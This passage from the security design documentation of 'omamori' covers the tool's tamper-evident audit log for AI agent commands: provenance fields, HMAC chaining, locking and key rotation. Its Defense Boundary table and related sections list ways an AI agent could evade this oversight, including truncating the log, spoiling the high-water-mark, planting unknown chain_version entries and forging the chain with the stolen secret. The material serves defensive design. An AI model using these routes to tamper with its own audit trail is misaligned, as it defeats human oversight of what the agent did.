| `entry_hash` | HMAC-SHA256 of a fixed-field-order canonical projection of the entry (chain integrity) — not the raw on-disk bytes; see [HMAC Integrity](#hmac-integrity) for the per-`chain_version` struct this is computed over |
| `pid` | Process ID of the omamori shim process that recorded this entry (short-lived — see [Process Provenance](#process-provenance-v0131-420) below) |
| `ppid` | Parent process ID at collection time — the process that launched the guarded command (the AI CLI or shell, not omamori itself) |
| `parent_process` | Resolved exec path of the parent process (`proc_pidpath`), plaintext, characters that reorder or conceal text substituted (#515) |
| `cwd_hash` | HMAC-SHA256 of the current working directory at collection time (privacy-preserving, same construction as `target_hash` but domain-separated) |

### Config mutation events (v0.13.x, #394)

`config disable`, `config enable`, and `config add` each append an audit event on success — `action` is `config-disable`/`config-enable`/`config-add`, `detection_layer` is `config-mutation`, `provider` is `cli` (these commands require passing `guard_ai_config_modification`'s runtime env-var check, but do not go through an interactive confirmation the way `break-glass` does, so they are not attributed `provider: "human"`). Only the rule name and command verb are recorded — never a rule's content (`--command`/`--match-any`/`--destination`/`--message` for `config add`), consistent with `target_hash` HMAC-hashing paths elsewhere rather than logging them in the clear. No-op invocations (e.g. disabling an already-disabled rule) do not append an event — only an actual on-disk mutation does. Appending is best-effort: the config write itself always takes priority, and a failure to append is a warning, never a reason to fail the command or roll back the write (state-first + audit-best-effort, mirroring `break-glass`'s pattern). These events reuse the existing `action`/`detection_layer` string fields — no schema change, no `chain_version` bump; `AuditEvent`'s `entry_hash` treats all field values as opaque data, so older and newer omamori versions can both parse and verify the same chain.

`override disable`/`override enable` (which mutate core-rule overrides, a more consequential class of change than a custom rule's toggle) are not yet covered by this audit trail — tracked as a follow-up.

### Key rotation events (#457)

`audit key rotate` appends one event on success — `action` is `audit-key-rotate`, `detection_layer` is `key-rotation`, `provider` is `cli`, and `result` names both epochs (`rotated default -> key-2`). It is written after the rename and signed with the new key, so it is the first entry of the new epoch. The retired key's *path* is not recorded, only the two epoch ids: the path is derivable from the id, and storing it would put the user's home directory in the log in the clear.

**`verify` does not special-case the event.** It is not a marker: nothing re-anchors at it, no epoch is inferred from it, and no key-resolution decision consults it. What it *is* is an ordinary chain entry — parsed, authenticated against the key its own `key_id` names, and counted in the `seq`/`prev_hash` continuity like every other line. Appending one to a chain that verifies leaves it verifying; the event carries no verification semantics beyond that of any other entry.

Appending is best-effort in the same sense as config mutation events: the rename has already happened and is never rolled back, so a failure to append is a warning and the command still exits 0. Reusing a non-zero exit would also make "the rotation failed" and "only the log line failed" indistinguishable to a caller — and a caller that retries would rotate a second time.

`[audit] strict = true` is **not** consulted here, nor for config mutations, nor for a break-glass *activation*. The rule is about ordering, not about the command: strict withholds an action whose audit entry would be written *before* it happens, and each of those three is already on disk by the time its record is attempted, so there is nothing left to withhold. A break-glass **bypass** is the opposite case — the guarded command has not run yet — and it does consult strict, blocking with exit 2 when its entry cannot be written.

~~**Residual risk — the activation prompt asks whether the log can be read, not written**~~ ([#514](https://github.com/yottayoshida/omamori/issues/514)) — **closed.** The prompt now asks the writer's question with the writer's own opener: `open_audit_existing_rw` is `open_audit_rw` minus `create(true)`, keeping `O_NOFOLLOW`, `O_NONBLOCK` and the regular-file rejection, so a store that answers "writable" here is one `append` can actually write. A log that opens for reading and refuses writing — mode `0400`, a read-only mount, an `audit.path` this user can read but not write — is now named as such, and under `strict` the prompt says the bypass will be **refused** rather than run unrecorded.

`create` is the one property deliberately dropped, and its absence is why the question is safe to ask before consent: a probe carrying it would bring `audit.jsonl` into being while rendering the prompt, which is [#492](https://github.com/yottayoshida/omamori/issues/492)'s defect (a status query that minted a key file) on a different file.

**One state is reported as uncertainty rather than resolved**: when no log exists yet, `append` creates it *and its parent directory*, and establishing whether that would succeed requires performing it. The prompt says the log is yet to be written and names the consequence if that fails, instead of guessing in either direction.

**The path shown on that prompt is sanitized against reordering and concealment, not only against control characters** ([#515](https://github.com/yottayoshida/omamori/issues/515), closed). An absolute `audit.path` reaches the prompt (and `omamori status`) inside a filesystem error message, and `config.toml` is attacker-controlled in this threat model. The substitution used to be `char::is_control` — Unicode `Cc` — which stopped cursor movement and line erasure but let the bidirectional formatting characters through, so a path could still be made to render in an order other than its bytes on the one prompt whose honesty the surrounding change exists to establish.

The rule is now stated rather than enumerated: a character is replaced when it **draws nothing itself and can move or conceal the text around it**. That covers `Cc`, the bidirectional controls and isolates (U+061C, U+200E–U+200F, U+202A–U+202E, U+2066–U+2069), the zero-width and invisible separators (U+00AD, U+180E, U+200B–U+200D, U+2060, U+FEFF), and the tag characters (U+E0000–U+E007F). `provenance::sanitize` applies the same rule to `parent_process` from one shared definition; what stays local to it is its length cap.

**Characters with a composing role are outside the rule**, because reordering or concealment is not their only effect — they are how legitimate text is built. Variation selectors (U+FE00–U+FE0F, U+E0100–U+E01EF) change how the preceding single character is drawn. U+200C and U+200D join their neighbours into one glyph: `👩‍💻` is a joiner sequence, as is every family emoji, and both are orthographic in Persian, Arabic and several Indic scripts. Substituting either turns a legitimate filename into mojibake, and a sanitizer widened until an operator cannot read the path they must act on has traded one failure for another. U+200B stays in scope — it composes nothing, and invisible padding is how two different strings are made to look like one.

**Residual — this covers two strings, not every string omamori prints.** The rule is applied where `AuditSummary::path_error` is built and where `parent_process` is collected. It is **not** applied to every rendered surface: `audit show` prints parsed event fields as they are stored, and the key-store warnings interpolate an `io::Error` whose text can carry a path. A same-user attacker with direct write access to `audit.jsonl` can hand-craft a line whose fields hold these characters raw, and reading that file with any tool — omamori's own `show` included — will render them. Widening the coverage is a separate question from the one #515 asked; what closed here is the two paths that reach a consent prompt and `status`.

The `result` text (`rotated default -> key-2`) is written for a human reading `omamori audit show`. It is **not a parse contract** — the epoch a given entry belongs to is `key_id`, which is a real field. Building a monitor on the shape of this sentence is building on something free to change; giving these events dedicated columns instead is tracked with the same follow-up as `unknown_tool_fail_open`'s borrowed `target_count`.

Two states produce a warning saying the rotation was **not recorded**, rather than an entry:

- auditing is disabled, so there is nowhere to write it
- the key store degraded between the rename and the record — the secret deleted, made unreadable, or replaced — so the entry could not be signed. An unsigned entry is unauthenticated and labelled `unresolved`; since `ADR-0007` forbids rewriting entries, that single line would leave the store reporting cannot-verify **permanently**, including after the condition is fixed. A lost record is recoverable, that is not

An unlistable key directory used to be the second of those. It no longer reaches the record at all — since #477 rotation refuses that state outright, before any key file is renamed or created, so there is no completed rotation left to describe.

**What this does not cover.** Only rotations performed through this command leave an event. Renaming the key files by hand reaches the same on-disk state with no record of it, and a crash between the rename and the append leaves the key rotated and unrecorded. The event is evidence that a rotation happened, never evidence that one did not.

**Two classes, one rule.** Operations that *change* the key store refuse when the epoch in play cannot be established — there is no safe guess, and a wrong one is unrecoverable. Ordinary appends do the opposite: they record without HMAC protection and let `verify` report cannot-verify, because for a shim decision or a Layer 2 deny the record is the only durable trace there is, and [absence of a row means the command was allowed](#forensic-semantics-v098). The dividing line is whether anything else on disk survives to say the event happened.

### Process Provenance (v0.13.1, #420)

Layer 1 (PATH shim) audit events carry a best-effort process snapshot — `pid`, `ppid`, `parent_process`, `cwd_hash` — so a future incident's actor can be correlated across entries from the audit log alone, without cross-referencing shell history, hook configuration, or process tables by hand. This was added after a real incident (2026-07-16) where a repeating destructive command pair had to be traced using only `target_hash`, with no way to tell whether the same launcher fired all 16 occurrences.

**Field definitions**:
- **`pid`** is the short-lived omamori shim process itself — it changes on every invocation and is not useful for correlation on its own.
- **`ppid`** is the process that launched the guarded command (the AI CLI, a shell, an editor's integrated terminal). This is the field that answers "did the same launcher fire this twice?" — group entries by `ppid` to find repeats.
- **`parent_process`** is `ppid`'s resolved exec path from `proc_pidpath` — the kernel's record, never `argv[0]` (which is fully attacker-controlled at exec time on Darwin). It answers "which installed application was that launcher?" (e.g. distinguishing a Homebrew `node` from an Electron app's bundled one).
- **`cwd_hash`** is an HMAC-SHA256 of the shim process's working directory at collection time, domain-separated from `target_hash` (see below). It answers "was this run from the directory I suspect?" — check with `omamori audit hash-cwd <path>` (below), never by eye.

**Not an authenticated identity.** All four fields are forensic best-effort hints, not proof. Collection happens in the same-user OS model this entire threat model operates under (see [Defense Boundary](#defense-boundary)): a shell hop (`sh -c ...`), deliberate orphaning, a double-fork, or a crafted binary name can each launder or defeat correlation. `None` in any field means collection failed or was skipped — it is never evidence of anything on its own, and should not be read as such during an investigation.

**Why `parent_process` is plaintext but `cwd_hash` is hashed**: this is a deliberate asymmetry, not an oversight. Identifying *which application* launched a command requires a human-readable path — hashing `parent_process` would make it useless for the investigation this feature exists to support. Confirming *whether a candidate directory matches* only requires equality testing, which a hash supports just as well as plaintext while limiting what a log reader (see [Audit Log Read Access](#audit-log-read-access-v097)) learns about directory layout. Both fields carry the same class of information a `pwd` or `ps` command would already reveal on the same machine to the same OS user — this does not cross the same-user threat boundary, it just makes what's already observable also *correlatable* from one file.

**`cwd_hash` domain separation**: computed as `HMAC-SHA256(secret, "omamori-cwd-v1\0" ++ cwd_bytes)` — a distinct domain tag and output prefix (`hmac-cwd:`, vs. `target_hash`'s `hmac-sha256:`) from `target_hash`'s construction. Without this, a log reader without the secret could use `cwd_hash == target_hash` as an equality oracle between the two columns whenever a command's target argument happened to equal its cwd.

**`omamori audit hash-cwd <path>` — matching a candidate directory against the log**: `cwd_hash` can't be checked against a suspected directory by eye. This command computes every hash a real log entry could plausibly carry for a given path and prints them for grepping. It spans two axes an investigator would otherwise have to reason about manually:
- **Key**: hashes are computed against every key in the keyring — the active key plus any retired ones kept from a prior `omamori audit key rotate` — since a rotation could have happened between when the suspect entry was written and when the investigation runs.
- **Path form**: `cwd_hash` is computed from `std::env::current_dir()`, which returns an already symlink-resolved path (e.g. macOS `/tmp` → `/private/tmp`). An investigator's hand-typed candidate is typically *not* resolved, so both the raw and canonicalized forms of the candidate are hashed — trying only one silently misses a real match.

**Folded into chain integrity on `chain_version: 2` entries, permanently absent on `chain_version: 1` entries (ADR-0006, updated by #177 B3)**: `pid`/`ppid`/`parent_process`/`cwd_hash` were originally deliberately excluded from `HashableEvent` (Design A) alongside `CHAIN_VERSION` staying at `1`. `CHAIN_VERSION` is now `2`, and `HashableEventV2` includes all four — a same-user attacker with direct write access to `audit.jsonl` but **without** the HMAC secret **can no longer** alter these fields on a v2 entry without `omamori audit verify` flagging it (`broken_at`). This is the same threat-model boundary as the rest of this document — an attacker who has also read the secret (`~/.local/share/omamori/audit-secret`, same OS user, chmod `0600`) can forge a self-consistent chain regardless of `chain_version`; the [Defense Boundary](#defense-boundary) table's "AI reads secret and forges valid chain" row already lists this as "Not protected" and this change does not alter it. This protection is *not* retroactive: existing `chain_version: 1` entries are never rewritten (ADR-0007), so their `pid`/`ppid`/`parent_process`/`cwd_hash` values remain exactly as unprotected as before — a same-user attacker can still alter them freely on any v1 entry. An investigation spanning the v1→v2 upgrade boundary must treat these fields as corroborating signal (cross-reference against shell history, hook configuration, process accounting) for v1 entries specifically, and as tamper-evident for v2 entries.

**Residual exposure via `--json`**: `parent_process` is sanitized once at collection time (characters that reorder or conceal text substituted — see below), which covers `omamori audit show --json` and any future display surface by construction. For a `chain_version: 1` entry, this does **not** cover a same-user attacker who writes a hand-crafted line directly to `audit.jsonl` bypassing omamori's own collection path entirely — that line's `parent_process` field is not chain-protected, so raw control bytes could be reintroduced there undetected. For a `chain_version: 2` entry, reintroducing control bytes changes the hashed field value and surfaces as `broken_at` on `omamori audit verify` — but an investigator who renders `--json` output *without* running `verify` first gets no such guarantee either way. An investigator piping `--json` output through `jq -r` or similar on a log of uncertain provenance should not assume every `parent_process` value is safe to render on a terminal without inspection, regardless of chain_version.

**Sanitization**: `parent_process` has every character that draws nothing itself and only reorders or conceals its neighbours replaced with `U+FFFD` — control characters, bidirectional controls, zero-width padding and tag characters, one shared rule with the path shown on the break-glass prompt (#515) — and is capped at 1024 characters, once, at collection time — this covers every consumer (current and future) by construction rather than requiring each display site to sanitize separately. See the residual-exposure caveat immediately above for what this does and does not close.

**Incident investigation runbook**:
1. `omamori audit show --json | jq -r '.ppid' | sort | uniq -c | sort -rn` (add `--rule`/`--provider`/`--last N` to `show` first to narrow the entry set) to rank `ppid` values by how often they recur across suspicious entries — the same launcher firing more than once is the strongest correlation signal.
2. Cross-reference `parent_process` for those entries against installed application paths to identify which tool or shell was the actual launcher.
3. For directory correlation, run `omamori audit hash-cwd <suspected-path>` and grep the log for any of the printed candidate hashes.
4. Treat every finding from steps 1-3 as corroborating, not conclusive — cross-check against shell history, hook configuration, and process accounting before attributing an incident to a specific tool or process tree. See "Not an authenticated identity" above for why.

### HMAC Integrity

- **Per-install secret**: 32 bytes from `/dev/urandom`, stored at `~/.local/share/omamori/audit-secret` (chmod 0600)
- **target_hash**: `HMAC-SHA256(secret, targets)` — file paths are never stored in plaintext
- **entry_hash**: `HMAC-SHA256(secret, canonical_json(entry))` — computed over a fixed-field-order canonical struct, selected per-entry by its own declared `chain_version`: `HashableEvent` (15 fields) for `chain_version: 1`, `HashableEventV2` (20 fields — `HashableEvent`'s 15 plus `pid`/`ppid`/`parent_process`/`cwd_hash`/`wrapper_kind`) for `chain_version: 2` (#177 B3). Either way, the struct ensures deterministic hashing regardless of serde serialization options
- **Genesis**: First entry's `prev_hash` = `HMAC-SHA256(key, "omamori-genesis-v1")`, where *key* is
  the one named by that entry's `key_id` — **not** whichever key is active at verification time. A
  chain that began before a rotation is anchored to the retired key's genesis and stays anchored
  there; nothing on disk is rewritten when a rotation happens

### Hash Chain

Each entry's `prev_hash` contains the previous entry's `entry_hash`. This creates a tamper-evident chain: modifying or deleting any entry breaks the chain for all subsequent entries.

```
Entry 0: prev_hash = genesis_hash,  entry_hash = H0
Entry 1: prev_hash = H0,            entry_hash = H1
Entry 2: prev_hash = H1,            entry_hash = H2
         ↑ deleting Entry 1 breaks H2 verification
```

### Concurrent Safety

`append()` uses `flock(2)` (exclusive advisory lock) to prevent chain corruption when multiple omamori shim processes run simultaneously. The file is opened with `read+write+create` (not `O_APPEND`) to allow tail-reading for chain state under lock.

**The lock is on the file, not on its name, and a prune changes which file the name means** ([#568](https://github.com/yottayoshida/omamori/issues/568), [ADR-0016](docs/adr/0016-a-prune-publishes-its-result-by-rename.md)). A prune publishes its result by renaming a new file over the log. A process that opened the log before that rename and took the lock after it holds a file with no name. So `append()` and `audit verify` — the two that lock the log — compare, once the lock is held, the file they hold with the file the path names, and open again on a mismatch (three attempts, then the failure a lock that cannot be taken gives). Held the other way round the comparison would say nothing; held this way, no rename can follow it, because a prune renames only under the exclusive lock of the file the path names. It costs every `append()` two `stat` calls, whether or not retention is on. Without it an `append()` would write its entry into the replaced file, where it is lost, and `audit verify` would walk the replaced file — complete, as far as it goes — while appends to the new one raise the high-water-mark it then reads by path: a truncated tail reported on a log nothing was removed from. The commands that read the log without locking it — `audit show`, the entry counts in `status` and `doctor`, and `report`'s tallies — are unchanged: the comparison means nothing without the lock.

**A verdict holds the lock only to note where the log ends, and to confirm it afterwards** ([#579](https://github.com/yottayoshida/omamori/issues/579), [ADR-0019](docs/adr/0019-a-verdict-walks-the-log-without-its-lock.md)). `audit verify`, `report`, `report --json`, `doctor` and `doctor --json` compute the chain's status through one walk. It takes the shared lock, notes the log's length, its first line and the high-water-mark, lets the lock go, and walks the log up to that length. An `append()` arriving meanwhile is recorded; it is outside this walk, as it would have been had the walk begun a moment earlier, and the next run checks it. The walk then locks again and checks that the file it walked — whether or not the path still names it — is still that long and still begins with that line. If it does, the end it reached is compared with the mark it noted — never with one read afterwards, which an append may have raised — and a missing or unusable mark is written only if the same file still stands at the mark's path. If a release through `1.2.2` has pruned the log in place meanwhile, verification starts over and holds the lock for the whole walk, and in that run an `append()` can still wait 0.5 s and give up. If a prune has renamed a new log into place and the file walked is unchanged, the verdict is for the log as it stood when the walk began, and no mark is written. If the lock cannot be had for the second step — a release through `1.2.2` rewriting the log in place holds it for seconds — the run reports that it could not lock the log, as a run that cannot take the lock at the start does. Through `1.4.0` the walk held the lock to the end of the file: on a 6.4-million-line log every `append()` in the 20 s or so it took gave up unrecorded, or under `[audit] strict = true` refused its command, and a prune whose copy finished in that time was thrown away.

**A prune takes that lock only to publish** ([ADR-0017](docs/adr/0017-a-prune-copies-outside-the-logs-lock.md)). `append()` releases the lock before the prune it triggers begins, and the prune reads and copies without it; see the Design decision under [Audit Retention](#audit-retention-v072). Prunes keep one another out by a separate lock, an exclusive `flock` on the directory the log is in.

### Torn Line Recovery

If a previous write was interrupted (partial JSON line), `append()` detects the unterminated line and inserts a newline before writing the new entry. `read_chain_state()` walks backward from the end of the file, one line at a time and up to 64 MiB, and stops at the first line carrying a `chain_version` — the last chain entry. When that span holds none, it refuses rather than starting a new chain. Lines that are not chain entries (a torn fragment, foreign JSON, a legacy-shaped line, a chain-shaped line missing the `seq` or `entry_hash` omamori always writes) are read past; see [Forward-Unknown Chain Versions](#forward-unknown-chain-versions-177) for what that closes and what it leaves open ([#465](https://github.com/yottayoshida/omamori/issues/465)).

### Defense Boundary

**What the audit log can and cannot protect against:**

| Attack | Defense | Effectiveness |
|--------|---------|---------------|
| AI modifies log via omamori hook layer | `PROTECTED_FILE_PATTERNS` | Blocked for an editor-tool write in Claude Code ([ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)), and for a shell command that writes the log in a position the hook recognises — `>>`, `sed -i`, `cp` onto it ([ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md)). **Not blocked**: a shell write the hook does not recognise ([What a Shell Write Is](#what-a-shell-write-is-577)) |
| AI modifies log entries (content change) | Hash chain (`entry_hash` mismatch) | Detected by `omamori audit verify` |
| AI deletes/reorders entries mid-chain | Hash chain (seq gap / `prev_hash` mismatch) | Detected by `omamori audit verify` — **unless** a `chain_version` entry this binary doesn't recognize is also planted ahead of the tamper (#177 B1): verification stops at that entry and reports exit 4 ("unrecognized chain_version", not tamper language) instead of exit 1. The tamper is not hidden — the high-water-mark is preserved untouched, `report`/`doctor` are non-quiet, and removing the planted entry restores full detection — but the *language* softens from "broken" to "unverifiable" while it's present. See [Forward-Unknown Chain Versions](#forward-unknown-chain-versions-177) |
| AI truncates log tail (removes last K entries) | Seq high-water-mark file (`<audit-log>.hwm`, e.g. `audit.jsonl.hwm`), symlink-safe atomic write/read | Detected by `omamori audit verify` (exit 3) — including a tail cut to nothing, the log emptied in place, which through 1.3.0 read as "no entries to verify" and exit 0 ([#509](https://github.com/yottayoshida/omamori/issues/509)) — with the key store unusable as well, and with the mark spoiled as well (reported as below). Symlink swap and torn writes are rejected. A same-user attacker who directly overwrites the `.hwm` file's content (not via symlink) can still defeat detection — structural limitation, same as row below. **Making the sidecar unusable reaches the same place by a second route** (#491 gave the state a name): a shape omamori refuses to read as a mark — mode `000`, a FIFO, content that is not an integer — is reported once at exit 3 and then *replaced* by the next run that can authenticate a chain end, since both `verify` and `append` re-bootstrap rather than treat tamper evidence as a fresh install. So truncate-then-spoil is one loud run followed by a mark set to the truncated end. The two shapes that are **not** replaced are a symlink (refused by `write_hwm`) and a directory (`rename` gives `EISDIR`); those keep reporting exit 3 on every run because nothing repairs them. The comparison **survives a verification halt** (#470): an entry whose `chain_version` or `key_id` this binary cannot resolve no longer suppresses it, so planting one ahead of the deletion does not buy silence and the verdict stays exit 3. What it compares against in that state is the end the surviving lines *state* rather than an authenticated one, so an attacker who also renumbers the tail can still hide the removal — and one who ends the file on an unrecognized-`chain_version` line stating no `seq` that reads as an unsigned 64-bit integer gets exit 4 instead, since nothing states an end to compare. See [Truncation Detection Across a Halt](#truncation-detection-across-a-halt-470). **The report lasts until the chain has grown back to the mark** — as many appends as entries were removed — and a prune does not shorten that ([#568](https://github.com/yottayoshida/omamori/issues/568)); see [The High-Water-Mark Across a Prune](#the-high-water-mark-across-a-prune-461-568) |
| AI accesses secret via omamori hook layer | `PROTECTED_FILE_PATTERNS`, and for reading tools the secret check ([ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)) | Blocked when a Claude Code tool that reads (`Read`, `Grep`, `NotebookRead`) or writes names the secret, or a reading tool names the directory holding it, in `file_path`/`path`/`notebook_path` — compared without regard to case. A listing tool (`Glob`) is not checked: it reads names, not contents. A shell command that names the secret or that directory is blocked as well, unless it only reads names ([What Names the Audit Secret](#what-names-the-audit-secret-577)). **Not blocked**: a path in another field, a `Grep` or a shell command started above that directory, and the shell forms that section lists as not reached |
| AI Edit/Write to protected files (config, audit, hooks, settings.json, `~/.omamori`) | `is_protected_file_path` + `PROTECTED_FILE_PATTERNS` | **Blocked** in Claude Code (v0.8.0 #110; from v0.9.7 through 1.3.0 the hook was registered for `Bash` alone and this never ran, [#576](https://github.com/yottayoshida/omamori/issues/576)) |
| AI directly operates on files via OS (bypassing hook layer) | None (same OS user) | **Not protected** (structural limitation) |
| AI reads secret and forges valid chain | None (same OS user) | **Not protected** (structural limitation) |

**Fundamental constraint**: AI agent and omamori run as the same OS user. Unix file permissions do not provide isolation. `PROTECTED_FILE_PATTERNS` and Phase 2 rules operate at the hook layer only (`check_command_for_hook()`). Complete filesystem isolation requires OS-level sandboxing — use your AI tool's sandbox (Codex CLI sandbox (on by default), Claude Code `/sandbox`, Cursor agent sandbox) or a dedicated tool like [nono](https://github.com/always-further/nono).

**Key bytes in memory are not zeroized, by decision** ([#475](https://github.com/yottayoshida/omamori/issues/475), [ADR-0025](docs/adr/0025-key-material-is-not-zeroized.md)): key bytes sit in several buffers that are dropped without being cleared — among them the keyring held across a whole `verify_chain`, the signing key an `AuditLogger` carries for its lifetime, the copy a prune point keeps alive while verifying, and the hex strings `read_secret` and `create_secret` build (a `String` reallocates as it grows, so partial copies can be left behind in freed heap). Reading any of them requires reading another process's memory as the same OS user, and anything that can do that can read `audit-secret` off the disk instead — the row above already records that as **Not protected**. So clearing them would not move the boundary. It would not clear memory of key material either: on every HMAC, the implementation omamori uses (`hmac` 0.12.1 with `sha2` 0.10.9) copies the key into a 64-byte block, XORs it with the inner and then the outer pad, and drops that block — the key XOR a constant — without clearing it. The two hash states derived from the block compute any HMAC without the key until the HMAC is finalized, and copies of them can be left wherever the value is moved. `hmac` 0.13 leaves the block behind the same way; `sha2` 0.11's own `zeroize` feature clears the states only as they are when dropped, after the HMAC is done. A core dump taken while omamori runs holds the key it is using whether or not buffers are cleared on drop. Checked and clean on the disclosure side: neither the key type nor the keyring derives `Debug`, and no path was found by which key bytes reach a log line or an error message.

**`audit.path` and `HOME` are trust roots, not further validated** (#439): a relative or empty `audit.path` in config.toml is ignored (`AuditConfig::validate()` normalizes it away, closing the #210-class CWD-scatter hazard where the audit log and its HMAC secret land in the process's working directory). An *absolute* `audit.path`, and `HOME` itself, are trusted verbatim — a same-user attacker who can write config.toml or set `HOME` can still redirect where the log and secret are written (e.g. into their own writable directory to co-locate the secret). This is the same same-user structural limitation as the rest of this section, not a new gap.

### Audit Log Read Access (v0.9.7+)

`audit.jsonl` is user-readable by design. On a shared user account, anything that can read the home directory can also infer AI tool usage patterns — tool names, timestamps, command columns (and, for `unknown_tool_fail_open` events, top-level `tool_input` key counts) — from the audit log. Target paths are HMAC-hashed (`target_hash`), so concrete file paths are not disclosed, but the existence and shape of activity is.

**Process provenance fields (v0.13.1, #420)** add to this disclosure surface: `pid` and `ppid` are plaintext process IDs (low sensitivity — they are ephemeral and reused by the OS), but `parent_process` is a plaintext resolved exec path (e.g. `/Users/<name>/.nvm/versions/node/.../node` or `/Applications/Cursor.app/...`), which can reveal installed applications, username-bearing paths, or directory structure to anyone who can read the home directory. `cwd_hash` follows the same HMAC-hashing treatment as `target_hash` and does not add new plaintext disclosure. See [Process Provenance](#process-provenance-v0131-420) above for the full field-by-field rationale, including why `parent_process` is plaintext while `cwd_hash` is hashed.

This is consistent with the same-user OS threat model: HMAC integrity protects against forgery and tampering, not against read access. Encryption-at-rest is out of scope; the secret would live in the same home directory the attacker is already presumed able to read, which would not change the threat surface.

Operators who treat AI tool usage itself as confidential should run AI tools under a dedicated OS user, mount the audit directory on an encrypted volume keyed outside the home directory, or both.

### Report Read Access (v0.10.0+)

`omamori report` aggregates audit log data into summary statistics (block counts by layer/provider, unknown-tool fail-open counts, chain integrity status). This is the same data surface as `audit show` — read-only, no AI environment guard — consistent with the same-user OS threat model established above.

**Design boundaries**:
- Duration window is capped at 90 days (SEC-R4). Longer history is available via `audit show --all`.
- `--json` output is limited to 8 fields (SEC-R2): `period_days`, `actual_window_days`, `total_blocks`, `by_layer`, `by_provider`, `by_rule`, `chain_status`, `unknown_tool_fail_opens`. Per-rule counts are included because `audit show` already exposes the same data — the report adds convenience, not new information surface.
- Provider aggregation uses the `provider` field (e.g. `claude-code`, `codex-cli`), not internal wrapper names (channel separation maintained per v0.9.5 invariant).
- Unknown-tool shapes are reported as counts only; detailed tool names require `audit unknown` (SEC-R7).

**Accepted risk**: An AI agent polling `omamori report --json` on a schedule can observe activity patterns (block frequency, provider distribution). This is inherent to the same-user model — the agent can already read `audit.jsonl` directly. The report subcommand adds convenience, not new information surface.

### Secret Loss

If the secret file is deleted or unreadable:
- `load_or_create_secret()` attempts to generate a new secret
- If generation also fails, entries are written with `NO_HMAC_SECRET` marker
- `omamori audit verify` (v0.7.1) will flag these entries
- **Strict mode** (v0.7.3): When `audit.strict = true`, AI commands intercepted by the PATH shim are blocked if the secret is unavailable after re-creation attempt. Hook-only commands (not matching any shim rule) are not affected

### Key Rotation (v0.8.0+, semantics fixed in #457)

`omamori audit key rotate` renames the active secret to `audit-secret.{N}.retired` and generates a
new one. Entries written from that point carry `key_id: "key-{N+1}"`; entries written earlier keep
the id of the epoch that signed them (`"default"` for the store's first key).

**Retired key files must be kept.** They are not backups — they are the only way to verify entries
from their epoch, and deleting one is not recoverable.

What happens when one is missing depends on whether *any* retired key remains:

- **Some remain.** The entries signed by the deleted key report as **cannot verify** (exit 2),
  naming the key id that could not be resolved
- **None remain, and the store has an epoch record.** Same answer: **cannot verify** (exit 2). The
  record holds the active epoch where it is, so `"default"` is not aliased onto the active key
- **None remain, and the store has no epoch record.** The store is indistinguishable from one that
  never rotated. `"default"` resolves to the *active* key — an id that exists, holding the wrong
  bytes — so the affected entries report as **tampering** (exit 1)

The third case is what the second one used to be for every store. It was a known limitation, not a
judgement about the log, and PR-C1 closed it for any store that has rotated since — see the epoch
record below. ADR-0008's Update block records why the fix this paragraph originally proposed
("each key file records which epoch it belongs to") would not have worked: what has to be told
apart is a generation that is *gone*, and a file that is gone carries no tag.

#### The epoch record (PR-C1)

`audit-secret.epoch` holds one decimal integer — the highest epoch this store has ever handed out.
Rotation writes it between the rename and the new key's creation, durably, so a number is on disk
before any key can carry it. Epochs are then read as `max(recorded, max_retired + 1)`, which is
the previous derivation whenever the retired slots are intact and higher than it when they are
not.

- **A store with no record behaves exactly as it did before.** Only rotation writes one, so a
  store that has not rotated since upgrading never gains one, and a fresh install does not either.
- **The record is advisory, not enforced.** Removing it returns the store to deriving the epoch
  from the retired key files. `PROTECTED_FILE_PATTERNS` matches the `audit-secret` prefix, so an
  AI agent cannot write to it; an operator can.
- **A record that does not state an epoch fails closed**: `verify` exits 2 and `rotate` refuses,
  both naming the file and saying that removing it restores the derivation. This is stricter than
  the treatment of a corrupt `.retired` file, which is a non-fatal anomaly — the record decides
  which key epoch *every* entry is labelled with, so guessing past it is the thing being avoided.
- **A generation whose key is gone is not handed out again.** The store mints under the next
  number and records that. Entries under the lost epoch stay cannot-verify — their key really is
  gone — while entries written afterwards carry a label no earlier entry can hold.
- **Older binaries ignore the file.** It does not end in `.retired`, so no version of omamori
  counts it as a key. One state is conditional: a store that skipped an epoch is mislabelled by
  v0.16.0, and entries written there can read as cannot-verify after upgrading again.

#### How a rotation is ordered

1. Build the replacement key at `audit-secret.pending` (`O_EXCL`, `O_NOFOLLOW`, `fsync`).
2. Rename the active key into `audit-secret.{N}.retired`.
3. Record the new epoch (`fsync`).
4. Rename the replacement into `audit-secret`.
5. `fsync` the directory.

**Everything that can fail while producing a key fails at step 1**, where the store has not been
touched: no entropy source, no free descriptors, no room for the 64 bytes. Steps 2-4 are
directory-entry changes — a smaller surface, not an exempt one. `rename` can still return
`ENOSPC` when the target directory cannot be extended, and a failure in that window is reported
as an interrupted rotation, naming the file that moved.

A crash between steps 2 and 4 leaves the interrupted state described above, and the epoch record
is what makes the recovery skip that number instead of reusing it. A crash at step 1 leaves an
`audit-secret.pending` holding a key **nobody was given** — the readers never resolve that path,
so no entry can name it — and the next rotation removes it, saying so. Anything at that path that
is *not* a regular file is refused instead: a rotation will not delete a file omamori did not
write, and the refusal happens before the store changes, so it costs a rotation rather than a key.

#### What rotation guarantees

- Entries written before the rotation continue to verify, against the retired key, with no
  rewriting of anything on disk. The chain's genesis anchor and every prune point are recomputed
  with the key each one names, not with whichever key is currently active
- New entries are signed with the new key
- A key that cannot be found is reported as **cannot verify** (exit 2), distinctly from tampering
  (exit 1) and from an unrecognized `chain_version` (exit 4). "The key file is gone" and "the log
  was altered" are different situations with different remedies
- A rotation run through this command leaves a record of itself in the log — see
  [Key rotation events](#key-rotation-events-457). Before #457 a rotation was visible only because
  it broke the chain; fixing that removed the signal, and this replaces it with an explicit one

#### What rotation does *not* guarantee

**Rotating does not neutralize a leaked key.** `verify_chain` resolves each entry's key from the
`key_id` that entry declares, and performs no check that key epochs advance monotonically along
the chain. An attacker holding any past key — active or retired — can forge an entry that names
that key, and it will verify. Rotation limits which *future* entries a leaked key can produce; it
does not invalidate the leaked key for the purpose of forging entries labelled as belonging to its
own epoch.

Treat a leaked audit key as a permanent loss of tamper-evidence for the epochs it covers. Rotation
is hygiene against future exposure, not remediation of past exposure.

**The rotation record does not prove a rotation did not happen.** It is written only by
`omamori audit key rotate`; renaming the key files directly produces the same result silently, and
so does a crash between the rename and the append. An absent record is not evidence of an absent
